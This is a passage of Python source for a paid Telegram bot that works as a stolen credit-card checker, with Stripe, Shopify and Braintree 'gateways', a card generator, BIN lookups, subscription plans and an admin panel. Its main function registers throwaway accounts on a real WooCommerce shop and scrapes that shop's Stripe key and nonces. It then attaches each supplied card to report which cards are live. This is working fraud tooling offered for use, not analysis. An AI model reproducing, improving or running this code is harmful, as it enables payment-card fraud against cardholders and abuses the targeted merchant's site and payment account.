        [Button.inline("/mpp", b"gw_help_mpp", icon=5444908424015934570)],
        [Button.inline("𝐁𝐚𝐜𝐤", b"getaways_kb", icon=5445350109862720603)],
    ]

def shopify_kb():
    return [
        [Button.inline("/sh", b"gw_help_sh", icon=5343649643685240676)],
        [Button.inline("/msh", b"gw_help_msh", icon=5444908424015934570)],
        [Button.inline("/addproxy", b"gw_help_addproxy", icon=5120722716260828125)],
        [Button.inline("𝐁𝐚𝐜𝐤", b"getaways_kb", icon=5445350109862720603)],
    ]


def braintree_kb():
    return [
        [Button.inline("/b3", b"gw_help_b3", icon=5343649643685240676)],
        [Button.inline("𝐁𝐚𝐜𝐤", b"getaways_kb", icon=5445350109862720603)],
    ]


def tools_kb():
    return [
        [Button.inline("𝐂𝐂 𝐆𝐞𝐧", b"tool_ccgen", icon=5447453226498552490),
         Button.inline("𝐁𝐢𝐧 𝐒𝐞𝐚𝐫𝐜𝐡", b"tool_binsearch", icon=5258396243666681152)],
        [Button.inline("𝐅𝐚𝐤𝐞 𝐈𝐧𝐟𝐨", b"tool_fake", icon=5445174334031166029),
         Button.inline("𝐒𝐩𝐥𝐢𝐭 𝐅𝐢𝐥𝐞𝐬", b"tool_split", icon=5444908424015934570)],
        [Button.inline("𝐁𝐢𝐧 𝐋𝐨𝐨𝐤𝐮𝐩", b"tool_binlookup", icon=5258396243666681152),
         Button.inline("𝐅𝐢𝐥𝐭𝐞𝐫", b"tool_filter", icon=5258396243666681152)],
        [Button.inline("𝐂𝐥𝐞𝐚𝐧 𝐅𝐢𝐥𝐞𝐬", b"tool_clean", icon=5445408306669582934),
         Button.inline("𝐒𝐡𝐮𝐟𝐟𝐥𝐞 𝐂𝐚𝐫𝐝𝐬", b"tool_shuffle", icon=5454245266305604993)],
        [Button.inline("𝐏𝐫𝐨𝐱𝐢𝐞𝐬", b"tool_proxies", icon=5120722716260828125)],
        [Button.inline("𝐁𝐚𝐜𝐤", b"menu_main", icon=5445350109862720603)],
    ]


def buy_kb():
    return [
        [Button.inline("𝟏 𝐇𝐨𝐮𝐫  —  𝟏𝟓", b"buy_plan_1h", icon=5343927661213279013)],
        [Button.inline("𝟏 𝐃𝐚𝐲   —  𝟓𝟎", b"buy_plan_1d", icon=5343927661213279013)],
        [Button.inline("𝟏 𝐖𝐞𝐞𝐤  —  𝟐𝟓𝟎", b"buy_plan_7d", icon=5343927661213279013)],
        [Button.inline("𝟏 𝐌𝐨𝐧𝐭𝐡 —  𝟖𝟎𝟎", b"buy_plan_30d", icon=5343927661213279013)],
        [Button.inline("𝐁𝐚𝐜𝐤 𝐓𝐨 𝐌𝐚𝐢𝐧", b"menu_main", icon=5445350109862720603)],
    ]


def account_kb():
    return [[Button.inline("𝐁𝐚𝐜𝐤", b"menu_main", icon=5445350109862720603)]]


def admin_panel_kb():
    return [
        [Button.inline("𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐔𝐬𝐞𝐫𝐬", b"admin_premium_list", icon=5343636681473935403),
         Button.inline("𝐒𝐭𝐚𝐭𝐢𝐬𝐭𝐢𝐜𝐬", b"admin_stats_btn", icon=5445146408153806223)],
        [Button.inline("𝐖𝐨𝐫𝐤𝐞𝐫𝐬", b"admin_workers", icon=5219943216781995020)],
        [Button.inline("𝐊𝐞𝐲 𝐌𝐚𝐧𝐚𝐠𝐞𝐫", b"admin_key_manager", icon=6266995104687330978),
         Button.inline("𝐔𝐬𝐞𝐫 𝐌𝐚𝐧𝐚𝐠𝐞𝐫", b"admin_user_manager", icon=5445174334031166029)],
        [Button.inline("𝐋𝐢𝐦𝐢𝐭𝐬 𝐌𝐚𝐧𝐚𝐠𝐞𝐫", b"admin_limits_manager", icon=5445146408153806223)],
        [Button.inline("𝐀𝐜𝐭𝐢𝐯𝐞 𝐒𝐜𝐚𝐧𝐬", b"admin_active_scans", icon=5219943216781995020)],
        [Button.inline("𝐁𝐚𝐧 𝐔𝐬𝐞𝐫", b"admin_ban", icon=5116151848855667552),
         Button.inline("𝐔𝐧𝐛𝐚𝐧", b"admin_unban", icon=5454386656628991407)],
        [Button.inline("𝐆𝐚𝐭𝐞𝐰𝐚𝐲𝐬 𝐂𝐨𝐧𝐭𝐫𝐨𝐥", b"admin_gateways_ctrl", icon=5219943216781995020)],
        [Button.inline("𝐁𝐚𝐜𝐤 𝐓𝐨 𝐌𝐚𝐢𝐧", b"menu_main", icon=5445350109862720603)],
    ]


def admin_back_kb():
    return [[Button.inline("𝐁𝐚𝐜𝐤 𝐓𝐨 𝐀𝐝𝐦𝐢𝐧", b"admin_panel", icon=5445350109862720603)]]


# ═══════════════════════════════════════════════════════════════
#              🎬 WORKER MANAGER
# ═══════════════════════════════════════════════════════════════

class WorkerManager:
    def __init__(self, max_workers=120, min_workers=10):
        self.max_workers = max_workers
        self.min_workers = min_workers
        self.current_workers = max_workers
        self.executor = ThreadPoolExecutor(max_workers=max_workers)
        self._lock = threading.Lock()

    def set_workers(self, count):
        count = max(self.min_workers, min(int(count), 200))
        with self._lock:
            self.current_workers = count
            self.max_workers = count
        logger.info(f"[WORKERS] set to {count}")
        return count

    def get_workers(self):
        return self.current_workers

    def get_status(self):
        cpu_count = os.cpu_count() or 4
        try:
            load_avg = os.getloadavg()
            cpu_percent = min(100, (load_avg[0] / cpu_count) * 100)
        except Exception:
            cpu_percent = 50
        active = sum(1 for s in ACTIVE_SCANS.values()
                     if isinstance(s, dict) and not s.get('stop_flag'))
        return {
            'current_workers': self.current_workers,
            'max_workers': self.max_workers,
            'cpu_percent': round(cpu_percent, 1),
            'active_scans': active,
        }


worker_manager = WorkerManager(max_workers=120, min_workers=10)


def generate_scan_id():
    return f"SCAN_{int(time.time())}_{random.randint(1000, 9999)}"


def get_active_scans():
    scans = []
    for user_id, data in ACTIVE_SCANS.items():
        if isinstance(data, dict):
            scans.append({
                'user_id': user_id,
                'scan_id': data.get('scan_id', 'Unknown'),
                'type': data.get('type', 'Unknown'),
                'total': data.get('total', 0),
                'processed': data.get('processed', 0),
                'start_time': data.get('start_time', time.time()),
                'status': 'Running' if not data.get('stop_flag', False) else 'Stopping'
            })
    return scans


def workers_kb():
    status = worker_manager.get_status()
    return [
        [Button.inline(f"⚡ 𝐂𝐮𝐫𝐫𝐞𝐧𝐭: {status['current_workers']}",
                       b"noop", style="success", icon=5219943216781995020)],
        [Button.inline("-10", b"workers_dec:10", icon=5445350109862720603),
         Button.inline("+10", b"workers_inc:10", icon=5445350109862720603)],
        [Button.inline("-25", b"workers_dec:25", icon=5445350109862720603),
         Button.inline("+25", b"workers_inc:25", icon=5445350109862720603)],
        [Button.inline("𝟓𝟎", b"workers_set:50", icon=5445146408153806223),
         Button.inline("𝟏𝟎𝟎", b"workers_set:100", icon=5445146408153806223),
         Button.inline("𝟏𝟐𝟎", b"workers_set:120", icon=5445146408153806223),
         Button.inline("𝟐𝟎𝟎", b"workers_set:200", icon=5445146408153806223)],
        [Button.inline("🔄 𝐑𝐞𝐟𝐫𝐞𝐬𝐡", b"admin_workers", icon=5454245266305604993)],
        [Button.inline("𝐁𝐚𝐜𝐤 𝐓𝐨 𝐀𝐝𝐦𝐢𝐧", b"admin_panel", icon=5445350109862720603)],
    ]


def workers_text():
    s = worker_manager.get_status()
    return premium_emoji(
        f"⚡ <b>𝐖𝐨𝐫𝐤𝐞𝐫𝐬 𝐏𝐚𝐧𝐞𝐥</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔥 <b>𝐂𝐮𝐫𝐫𝐞𝐧𝐭:</b> <code>{s['current_workers']}</code>\n"
        f"📊 <b>𝐌𝐚𝐱:</b> <code>{s['max_workers']}</code>\n"
        f"🖥️ <b>𝐂𝐏𝐔:</b> <code>{s['cpu_percent']}%</code>\n"
        f"🎯 <b>𝐀𝐜𝐭𝐢𝐯𝐞 𝐒𝐜𝐚𝐧𝐬:</b> <code>{s['active_scans']}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👇 𝐂𝐡𝐨𝐨𝐬𝐞 𝐧𝐞𝐰 𝐯𝐚𝐥𝐮𝐞:"
    )


# ═══════════════════════════════════════════════════════════════
#              🖥️ /bot — SERVER REPORT (ADMIN ONLY)
# ═══════════════════════════════════════════════════════════════

def _fmt_bytes(n):
    try:
        n = float(n)
    except Exception:
        return "N/A"
    for unit in ["B", "KB", "MB", "GB", "TB", "PB"]:
        if abs(n) < 1024.0:
            return f"{n:,.2f} {unit}"
        n /= 1024.0
    return f"{n:,.2f} EB"


def _fmt_uptime(seconds):
    try:
        seconds = int(seconds)
    except Exception:
        return "N/A"
    days, rem = divmod(seconds, 86400)
    hours, rem = divmod(rem, 3600)
    minutes, secs = divmod(rem, 60)
    parts = []
    if days:
        parts.append(f"{days}d")
    if hours or days:
        parts.append(f"{hours}h")
    if minutes or hours or days:
        parts.append(f"{minutes}m")
    parts.append(f"{secs}s")
    return " ".join(parts)


def _read_proc_meminfo():
    """قراءة /proc/meminfo على Linux (Railway)"""
    try:
        info = {}
        with open("/proc/meminfo", "r") as f:
            for line in f:
                parts = line.split(":")
                if len(parts) == 2:
                    key = parts[0].strip()
                    val = parts[1].strip().split()
                    if val:
                        try:
                            info[key] = int(val[0]) * 1024  # kB -> bytes
                        except ValueError:
                            pass
        return info
    except Exception:
        return {}


def _read_proc_netdev():
    """قراءة بيانات الشبكة من /proc/net/dev"""
    try:
        rx_total = 0
        tx_total = 0
        with open("/proc/net/dev", "r") as f:
            for line in f:
                if ":" not in line:
                    continue
                iface, stats = line.split(":", 1)
                if iface.strip() in ("lo",):
                    continue
                fields = stats.split()
                if len(fields) >= 9:
                    rx_total += int(fields[0])
                    tx_total += int(fields[8])
        return rx_total, tx_total
    except Exception:
        return None, None


def _read_loadavg():
    try:
        la = os.getloadavg()
        return la[0], la[1], la[2]
    except Exception:
        return None, None, None


def _read_uptime_seconds():
    try:
        with open("/proc/uptime", "r") as f:
            return float(f.read().split()[0])
    except Exception:
        return None


def _cpu_info():
    """عدد الأنوية + الموديل إن أمكن"""
    cores = os.cpu_count() or 0
    model = None
    try:
        with open("/proc/cpuinfo", "r") as f:
            for line in f:
                if line.lower().startswith("model name"):
                    model = line.split(":", 1)[1].strip()
                    break
    except Exception:
        pass
    return cores, model


def build_server_report():
    """بناء تقرير احترافي عن السيرفر — Railway/Linux"""
    lines = []
    lines.append("🖥️ <b>𝐒𝐄𝐑𝐕𝐄𝐑 𝐑𝐄𝐏𝐎𝐑𝐓</b>")
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━")

    # ── 1) SYSTEM ──────────────────────────────
    lines.append("📦 <b>𝐒𝐘𝐒𝐓𝐄𝐌</b>")
    os_name = platform.system() or "N/A"
    os_release = platform.release() or "N/A"
    os_version = platform.version() or "N/A"
    arch = platform.machine() or "N/A"
    hostname = socket.gethostname() or "N/A"
    lines.append(f"├ 🐧 OS: <code>{escape(os_name)} {escape(os_release)}</code>")
    lines.append(f"├ 🏗️ Arch: <code>{escape(arch)}</code>")
    lines.append(f"├ 🏷️ Hostname: <code>{escape(hostname)}</code>")
    lines.append(f"└ 🐍 Python: <code>{escape(platform.python_version())}</code>")
    lines.append("")

    # ── 2) CPU ─────────────────────────────────
    lines.append("⚙️ <b>𝐂𝐏𝐔</b>")
    cores, model = _cpu_info()
    l1, l5, l15 = _read_loadavg()
    lines.append(f"├ 🧠 Cores: <code>{cores if cores else 'N/A'}</code>")
    if model:
        lines.append(f"├ 🔩 Model: <code>{escape(model)}</code>")
    if l1 is not None:
        lines.append(f"├ 📊 Load 1m: <code>{l1:.2f}</code>")
        lines.append(f"├ 📊 Load 5m: <code>{l5:.2f}</code>")
        lines.append(f"└ 📊 Load 15m: <code>{l15:.2f}</code>")
    else:
        lines.append("└ 📊 Load: <code>N/A</code>")
    lines.append("")

    # ── 3) RAM ─────────────────────────────────
    lines.append("🧠 <b>𝐑𝐀𝐌</b>")
    mem = _read_proc_meminfo()
    if mem:
        total = mem.get("MemTotal", 0)
        avail = mem.get("MemAvailable", mem.get("MemFree", 0))
        used = max(total - avail, 0)
        pct = (used / total * 100) if total else 0
        lines.append(f"├ 📦 Total: <code>{_fmt_bytes(total)}</code>")
        lines.append(f"├ 🔥 Used : <code>{_fmt_bytes(used)}</code> ({pct:.1f}%)")
        lines.append(f"└ 💚 Free : <code>{_fmt_bytes(avail)}</code>")
    else:
        lines.append("└ <code>N/A</code>")
    lines.append("")

    # ── 4) DISK ────────────────────────────────
    lines.append("💾 <b>𝐃𝐈𝐒𝐊</b>")
    try:
        du = shutil.disk_usage("/")
        pct = (du.used / du.total * 100) if du.total else 0
        lines.append(f"├ 📦 Total: <code>{_fmt_bytes(du.total)}</code>")
        lines.append(f"├ 🔥 Used : <code>{_fmt_bytes(du.used)}</code> ({pct:.1f}%)")
        lines.append(f"└ 💚 Free : <code>{_fmt_bytes(du.free)}</code>")
    except Exception:
        lines.append("└ <code>N/A</code>")
    lines.append("")

    # ── 5) UPTIME ──────────────────────────────
    lines.append("⏱️ <b>𝐔𝐏𝐓𝐈𝐌𝐄</b>")
    sys_up = _read_uptime_seconds()
    if sys_up is not None:
        lines.append(f"├ 🖥️ Server: <code>{_fmt_uptime(sys_up)}</code>")
    else:
        lines.append("├ 🖥️ Server: <code>N/A</code>")
    bot_up = time.time() - BOT_START_TIME
    lines.append(f"└ 🤖 Bot   : <code>{_fmt_uptime(bot_up)}</code>")
    lines.append("")

    # ── 6) NETWORK ─────────────────────────────
    lines.append("🌐 <b>𝐍𝐄𝐓𝐖𝐎𝐑𝐊</b>")
    rx, tx = _read_proc_netdev()
    if rx is not None:
        lines.append(f"├ 📥 Received: <code>{_fmt_bytes(rx)}</code>")
        lines.append(f"└ 📤 Sent    : <code>{_fmt_bytes(tx)}</code>")
    else:
        lines.append("├ 📥 Received: <code>N/A</code>")
        lines.append("└ 📤 Sent    : <code>N/A</code>")

    return "\n".join(lines)


@bot.on(events.NewMessage(pattern=r'^/bot$'))
async def bot_report_handler(event):
    user_id = event.sender_id

    # حماية: صاحب البوت فقط
    if user_id not in ADMIN_ID:
        return

    try:
        report = build_server_report()
        await event.reply(premium_emoji(report), parse_mode='html', link_preview=False)
    except Exception as e:
        logger.error(f"[/bot] error: {e}")
        await event.reply(premium_emoji("⚠️ <b>Failed to build report.</b>"), parse_mode='html')

    
# ═══════════════════════════════════════════════════════════════
#              ⚡ STRIPE AUTH (/st1 /mst)
# ═══════════════════════════════════════════════════════════════

_SECRET_SITE = "https://shop.hi-way.co.uk"
_SECRET_TIMEOUT = 45
_SECRET_BIN_CACHE = {}

_SECRET_STRIPE_MAP = {
    'card_declined': 'Card Declined', 'generic_decline': 'Generic Decline',
    'do_not_honor': 'Do Not Honor', 'lost_card': 'Lost Card',
    'stolen_card': 'Stolen Card', 'pickup_card': 'Pickup Card',
    'restricted_card': 'Restricted Card', 'security_violation': 'Security Violation',
    'service_not_allowed': 'Service Not Allowed',
    'transaction_not_allowed': 'Transaction Not Allowed',
    'card_not_supported': 'Card Not Supported',
    'currency_not_supported': 'Currency Not Supported',
    'duplicate_transaction': 'Duplicate Transaction',
    'expired_card': 'Expired Card', 'incorrect_cvc': 'Incorrect CVC',
    'invalid_cvc': 'Invalid CVC', 'invalid_number': 'Invalid Card Number',
    'incorrect_number': 'Incorrect Card Number',
    'invalid_expiry_month': 'Invalid Expiry Month',
    'invalid_expiry_year': 'Invalid Expiry Year',
    'incorrect_zip': 'Incorrect ZIP', 'invalid_amount': 'Invalid Amount',
    'processing_error': 'Processing Error', 'reenter_transaction': 'Reenter Transaction',
    'try_again_later': 'Try Again Later', 'fraudulent': 'Fraudulent',
    'merchant_blacklist': 'Merchant Blacklist', 'not_permitted': 'Not Permitted',
    'card_velocity_exceeded': 'Card Velocity Exceeded',
    'withdrawal_count_limit_exceeded': 'Withdrawal Limit Exceeded',
}


def _secret_classify(err):
    code = (err.get('code') or '').lower()
    decline = (err.get('decline_code') or '').lower()
    msg = err.get('message', '') or ''
    for k in (decline, code):
        if k in _SECRET_STRIPE_MAP:
            return _SECRET_STRIPE_MAP[k]
    if 'declined' in msg.lower():
        return 'Card Declined'
    return msg[:100] or 'Declined'


def _secret_bin_info(card_number):
    bin_num = str(card_number)[:6]
    if bin_num in _SECRET_BIN_CACHE:
        return _SECRET_BIN_CACHE[bin_num]
    info = {'bin': bin_num, 'brand': '-', 'type': '-', 'level': '-',
            'bank': '-', 'country': '-', 'flag': '🏳️'}
    try:
        r = requests.get(f"https://bins.antipublic.cc/bins/{bin_num}",
                         timeout=8, verify=False)
        if r.status_code == 200:
            d = r.json()
            info['brand'] = d.get('brand', '-') or '-'
            info['type'] = d.get('type', '-') or '-'
            info['level'] = d.get('level', '-') or '-'
            info['bank'] = d.get('bank', '-') or '-'
            info['country'] = d.get('country_name', '-') or '-'
            info['flag'] = d.get('country_flag', '🏳️') or '🏳️'
    except Exception:
        pass
    _SECRET_BIN_CACHE[bin_num] = info
    return info


def _secret_check_card(ccx):
    """Stripe Auth"""
    ccx = ccx.strip()
    parts = ccx.split("|")
    if len(parts) != 4:
        return {'status': 'DECLINED', 'message': 'Invalid format', 'card': ccx}

    n = parts[0].strip()
    mm = parts[1].strip().zfill(2)
    yy = parts[2].strip()
    cvc = parts[3].strip()
    if "20" in yy:
        yy = yy.split("20")[1]
    card_display = f"{n}|{mm}|{yy}|{cvc}"

    user = generate_user_agent()
    r = requests.Session()
    r.verify = False
    r.headers.update({'user-agent': user})

    try:
        res = r.get(f"{_SECRET_SITE}/my-account/", headers={'user-agent': user},
                     timeout=_SECRET_TIMEOUT).text
        reg2 = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', res)
        if not reg2:
            return {'status': 'DECLINED', 'message': 'Page not found', 'card': card_display}
        reg = reg2.group(1)
    except Exception as e:
        return {'status': 'DECLINED', 'message': f'Page error: {str(e)[:80]}', 'card': card_display}

    username = f'u_{uuid.uuid4().hex[:8]}'
    email = f'u_{uuid.uuid4().hex[:8]}@gmail.com'
    password = f'P_{uuid.uuid4().hex[:8]}!'

    try:
        r.post(f"{_SECRET_SITE}/my-account/", headers={'user-agent': user},
                data={'username': username, 'email': email, 'password': password,
                      'woocommerce-register-nonce': reg, 'register': 'Register'},
                timeout=_SECRET_TIMEOUT)
    except Exception as e:
        return {'status': 'DECLINED', 'message': f'Register: {str(e)[:80]}', 'card': card_display}

    stripe_card_data = {}
    try:
        res3 = r.get(f"{_SECRET_SITE}/my-account/add-payment-method/",
                      headers={'user-agent': user}, timeout=_SECRET_TIMEOUT)
        pk_match = re.search(r'(pk_(live|test)_[A-Za-z0-9_-]+)', res3.text)
        if not pk_match:
            return {'status': 'DECLINED', 'message': 'PK not found', 'card': card_display}
        pk_live = pk_match.group(1)
        acct_match = re.search(r'(acct_[A-Za-z0-9_-]+)', res3.text)
        acct = f'&_stripe_account={acct_match.group(1)}' if acct_match else ''
        addnonce2 = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', res3.text)
        addnonce3 = re.search(r'"createSetupIntentNonce":"(.*?)"', res3.text)
        if addnonce2:
            addnonce = addnonce2.group(1)
        elif addnonce3:
            addnonce = addnonce3.group(1)
        else:
            return {'status': 'DECLINED', 'message': 'Nonce not found', 'card': card_display}
    except Exception as e:
        return {'status': 'DECLINED', 'message': f'Extract: {str(e)[:80]}', 'card': card_display}

    try:
        headers_stripe = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': user,
        }
        data = (
            f'type=card'
            f'&card[number]={n}'
            f'&card[cvc]={cvc}'
            f'&card[exp_year]={yy}'
            f'&card[exp_month]={mm}'
            f'&allow_redisplay=unspecified'
            f'&billing_details[address][postal_code]=10080'
            f'&billing_details[address][country]=US'
            f'&payment_user_agent=stripe.js%2F6c35f76878%3B+stripe-js-v3%2F6c35f76878%3B+payment-element%3B+deferred-intent'
            f'&key={pk_live}{acct}'
        )
        res4 = r.post('https://api.stripe.com/v1/payment_methods',
                       data=data, headers=headers_stripe,
                       timeout=_SECRET_TIMEOUT).json()
        if 'id' in res4:
            payment_id = res4['id']
            c = res4.get('card', {}) or {}
            stripe_card_data = {
                'brand': (c.get('brand') or '').upper() or '-',
                'last4': c.get('last4', '-'),
                'funding': (c.get('funding') or '').upper() or '-',
                'country': (c.get('country') or '').upper() or '-',
                'exp_month': c.get('exp_month', '-'),
                'exp_year': c.get('exp_year', '-'),
                'network': (c.get('network') or '').upper() or '-',
                'issuer': c.get('issuer') or '-',
            }
        else:
            if 'error' in res4:
                err = res4['error']
                original_msg = (err.get('message') or '').strip() or 'Declined'
                return {
                    'status': 'DECLINED', 'message': original_msg, 'card': card_display,
                    'raw': json.dumps(res4)[:500],
                    'stripe_code': err.get('code', ''),
                    'stripe_decline': err.get('decline_code', ''),
                    'stripe_card': stripe_card_data,
                }
            return {'status': 'DECLINED', 'message': 'No pm_id',
                    'card': card_display, 'raw': json.dumps(res4)[:500]}
    except Exception as e:
        return {'status': 'DECLINED', 'message': f'Stripe: {str(e)[:80]}', 'card': card_display}

    try:
        final_headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'Referer': f'{_SECRET_SITE}/my-account/add-payment-method/',
            'Origin': _SECRET_SITE,
            'user-agent': user,
        }
        data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': addnonce,
        }
        r5r = r.post(f'{_SECRET_SITE}/wp-admin/admin-ajax.php',
                      data=data, headers=final_headers, timeout=_SECRET_TIMEOUT)
        response_text = r5r.text.strip()

        if 'Payment method added successfully' in response_text:
            return {'status': 'APPROVED', 'message': 'Payment method added successfully',
                    'card': card_display, 'stripe_card': stripe_card_data,
                    'raw': response_text[:500]}

        try:
            jr = r5r.json()
            if jr.get('success') is True:
                d_ = jr.get('data', {})
                msg = d_.get('message', '') if isinstance(d_, dict) else ''
                if 'added successfully' in msg.lower() or 'success' in msg.lower():
                    return {'status': 'APPROVED', 'message': msg or 'Payment method added successfully',
                            'card': card_display, 'stripe_card': stripe_card_data,
                            'raw': json.dumps(jr)[:500]}
            if 'data' in jr and isinstance(jr['data'], dict):
                status_field = (jr['data'].get('status') or '').lower()
                if status_field in ('requires_action', 'requires_confirmation'):
                    return {'status': 'APPROVED',
                            'message': f'Approved ({status_field.replace("_", " ").title()})',
                            'card': card_display, 'stripe_card': stripe_card_data,
                            'raw': json.dumps(jr)[:500]}
            if 'data' in jr and isinstance(jr['data'], dict) and 'error' in jr['data']:
                err = jr['data']['error']
                if isinstance(err, dict):
                    original_msg = (err.get('message') or '').strip() or 'Card Declined'
                    return {'status': 'DECLINED', 'message': original_msg, 'card': card_display,
                            'stripe_card': stripe_card_data, 'raw': json.dumps(jr)[:500],
                            'stripe_code': err.get('code', ''),
                            'stripe_decline': err.get('decline_code', '')}
                return {'status': 'DECLINED', 'message': str(err).strip()[:200] or 'Declined',
                        'card': card_display, 'stripe_card': stripe_card_data,
                        'raw': json.dumps(jr)[:500]}
        except Exception:
            pass

        clean_text = re.sub(r'<[^>]+>', '', response_text).strip()
        clean_text = clean_text.strip('"').strip()
        if not clean_text:
            clean_text = 'Card Declined'
        return {'status': 'DECLINED', 'message': clean_text[:200], 'card': card_display,
                'stripe_card': stripe_card_data, 'raw': response_text[:500]}
    except Exception as e:
        return {'status': 'DECLINED', 'message': f'Confirm: {str(e)[:80]}', 'card': card_display}


def _build_approved_msg(card, took, first_name, username, is_vip, stripe_card=None, real_response=None):
    if stripe_card is None:
        stripe_card = {}
    if not real_response:
        real_response = 'Payment method added successfully'
    info = _secret_bin_info(card.split('|')[0])
    brand = (stripe_card.get('brand') or info.get('brand') or '-').upper()
    funding = (stripe_card.get('funding') or info.get('type') or '-').upper()
    level = (info.get('level') or '-').upper()
    bin_line = f"{brand} - {funding} - {level}"
    bank_line = f"{info.get('bank', '-')} - {info.get('flag', '🏳️')}"
    country_line = f"{info.get('country', '-')} [ {info.get('flag', '🏳️')} ]"
    user_display = f"{first_name}"
    if is_vip:
        user_display += " . [𝗩𝗜𝗣]"
    elif username:
        user_display += f" . @{username}"
    return (
        f"<b>𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝</b> ✅\n"
        f"\n"
        f"<b>𝗖𝗖</b> ⇾ <code>{card}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ {real_response} \n"
        f"\n"
        f"<b>𝐁𝐢𝐧</b> ➜ {bin_line}\n"
        f"<b>𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
        f"<b>𝐂𝐨𝐮𝐧𝐭𝐫𝐲</b> ➜ {country_line}\n"
        f"\n"
        f"<b>𝗧𝗼𝗼𝗸</b> {took:.1f}𝐬\n"
        f"<b>𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {user_display}"
    )


def _build_declined_msg(card, took, first_name, username, is_vip, stripe_card=None, real_response=None):
    if stripe_card is None:
        stripe_card = {}
    if not real_response:
        real_response = 'Card Declined'
    info = _secret_bin_info(card.split('|')[0])
    brand = (stripe_card.get('brand') or info.get('brand') or '-').upper()
    funding = (stripe_card.get('funding') or info.get('type') or '-').upper()
    level = (info.get('level') or '-').upper()
    bin_line = f"{brand} - {funding} - {level}"
    bank_line = f"{info.get('bank', '-')} - {info.get('flag', '🏳️')}"
    country_line = f"{info.get('country', '-')} [ {info.get('flag', '🏳️')} ]"
    user_display = f"{first_name}"
    if is_vip:
        user_display += " . [𝗩𝗜𝗣]"
    elif username:
        user_display += f" . @{username}"
    return (
        f"<b>𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝</b> ❌\n"
        f"\n"
        f"<b>𝗖𝗖</b> ⇾ <code>{card}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ {real_response} \n"
        f"\n"
        f"<b>𝐁𝐢𝐧</b> ➜ {bin_line}\n"
        f"<b>𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
        f"<b>𝐂𝗼𝘂𝗻𝘁𝗿𝘆</b> ➜ {country_line}\n"
        f"\n"
        f"<b>𝗧𝗼𝗼𝗸</b> {took:.1f}𝐬\n"
        f"<b>𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {user_display}"
    )


def _build_shopify_msg(card, took, first_name, username, is_vip,
                       status, message, site, price, attempts=1, gateway='Shopify'):
    info = _secret_bin_info(card.split('|')[0])
    brand = (info.get('brand') or '-').upper()
    funding = (info.get('type') or '-').upper()
    level = (info.get('level') or '-').upper()
    bin_line = f"{brand} - {funding} - {level}"
    bank_line = f"{info.get('bank', '-')} - {info.get('flag', '🏳️')}"
    country_line = f"{info.get('country', '-')} [ {info.get('flag', '🏳️')} ]"
    user_display = first_name
    if is_vip:
        user_display += " . [𝗩𝗜𝗣]"
    elif username:
        user_display += f" . @{username}"

    if status == 'Charged':
        header = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 💎"
    elif status == 'Approved':
        header = "𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 ✅"
    elif status == 'Declined':
        header = "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝 ❌"
    else:
        header = "𝐄𝐫𝐫𝐨𝐫 ⚠️"

    site_short = site.replace('https://', '').replace('http://', '').replace('www.', '')[:40]
    response_text = (message or '-')
    if len(response_text) > 100:
        response_text = response_text[:97] + "..."

    return (
        f"<b>{header}</b>\n"
        f"\n"
        f"<b>𝗖𝗖</b> ⇾ <code>{card}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ <code>{response_text}</code>\n"
        f"<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> ⇾ {gateway}\n"
        f"<b>𝗣𝗿𝗶𝗰𝗲</b> ⇾ ${price:.2f}\n"
        f"\n"
        f"<b>𝐁𝐢𝐧</b> ➜ {bin_line}\n"
        f"<b>𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
        f"<b>𝐂𝗼𝘂𝗻𝘁𝗿𝘆</b> ➜ {country_line}\n"
        f"\n"
        f"<b>𝗧𝗼𝗼𝗸</b> {took:.1f}𝐬\n"
        f"<b>𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {user_display}"
    )


# ═══════════════════════════════════════════════════════════════
#              ⚡ STRIPE AUTH COMMANDS (/st1 /mst)
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'/st1(?:\s+(.+))?'))
async def st_command(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username or ""

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if not is_gateway_active("stripe"):
        await gateway_maintenance_reply(event, "stripe")
        return

    ok, remaining = check_daily_limit(user_id)
    if not ok:
        await event.reply(premium_emoji("⚠️ <b>𝐃𝐚𝐢𝐥𝐲 𝐋𝐢𝐦𝐢𝐭 𝐑𝐞𝐚𝐜𝐡𝐞𝐝!</b>"), parse_mode='html')
        return

    text = event.pattern_match.group(1)
    card_input = None
    if text:
        card_input = text.strip()
    elif event.reply_to_msg_id:
        reply = await event.get_reply_message()
        if reply and reply.text:
            card_input = reply.text.strip()

    if not card_input:
        await event.reply(premium_emoji(
            "💎 <b>𝐂𝐚𝐫𝐝 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
